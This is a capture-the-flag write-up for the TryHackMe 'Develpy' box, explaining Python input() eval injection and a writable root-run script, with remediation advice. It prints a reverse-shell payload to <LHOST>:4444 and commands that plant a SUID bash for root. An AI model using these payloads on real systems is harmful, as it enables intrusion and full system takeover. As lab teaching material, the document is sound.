# Develpy - TryHackMe (Medium)

**Techniques:** Remote code execution via Python `input()` eval-injection, writable
root-run script leading to SUID privilege escalation

## Overview

A custom TCP service on a non-standard port passes raw user input straight into Python's
`input()`, which evaluates it as code rather than treating it as a plain string - a textbook
Python 2-era RCE primitive. That gets an initial shell as a low-privileged user, who turns out
to have write access to a script that's executed as root, making the jump to a full root shell
trivial.

## Recon

```bash
rustscan -a 10.114.140.38 -b 1000 -t 3000 --ulimit 5000 -- -A -Pn -T4 -sC -sV
```

```
PORT      STATE SERVICE           VERSION
10000/tcp open  snet-sensor-mgmt? syn-ack
```

Only one open port, on a non-standard service that nmap can't fingerprint. Its banner is
unusual enough to be worth reading directly:

```
Private 0days
Please enther number of exploits to send??:
```

Nmap's own probes trip it into throwing Python tracebacks (`NameError: name 'GET' is not
defined`, etc.), which is the giveaway: whatever is read from the socket is being passed
straight into something like Python's `input()`/`eval()`, not just printed back.

## Initial Access - `input()` Eval Injection

Connecting directly and sending a Python expression instead of a number confirms it:

```bash
nc 10.114.140.38 10000
```

```
Please enther number of exploits to send??: __import__("os").system("bash -c 'bash -i >& /dev/tcp/<LHOST>/4444 0>&1'")
```

```bash
nc -lvnp 4444
```

The "exploit count" prompt evaluates whatever's typed as a Python expression, so a one-liner
using `os.system` is enough to get a shell with no actual exploit needed - the service's own
"Private 0days" banner is, ironically, the vulnerability.

This lands a shell as `king`.

## Privilege Escalation: king → root (writable root-run script)

```bash
ls
```

```
bin.save
credentials.png
exploit.py
root.sh
run.sh
user.txt
```

`root.sh` is writable by `king` and - judging by its name next to `run.sh` - is the script
something else on the box executes as root. Replacing its contents with a payload and waiting
for it to run turns that into a root-owned SUID bash:

```bash
rm root.sh
printf '#!/bin/bash\nchmod +s /bin/bash\n' > root.sh
```

After it fires, `/bin/bash` carries the SUID bit, and dropping privileges with `-p` gives a
root shell directly:

```bash
bash -p
```

```bash
cat user.txt
# [REDACTED]
cat /root/root.txt
# [REDACTED]
```

**Why this works:** a script run automatically as root was writable by an unprivileged user,
so controlling its contents was equivalent to controlling what root executes next. Setting the
SUID bit on `bash` turns that one-shot execution into a standing privilege escalation path.

## Root Cause & Remediation

- **User input evaluated as code** - the service passed attacker-controlled input straight into
  `input()`/`eval()`, giving remote code execution with no exploit required beyond a single
  Python expression. Fix: never evaluate untrusted input as code; parse and validate it as data
  instead.
- **Root-run script writable by a lower-privileged user** - whatever runs `root.sh` as root
  trusted a file an unprivileged user could overwrite. Fix: scripts executed with elevated
  privileges must live in directories not writable by the users running under them, and
  permissions should be audited whenever a cron job or service runs as root.
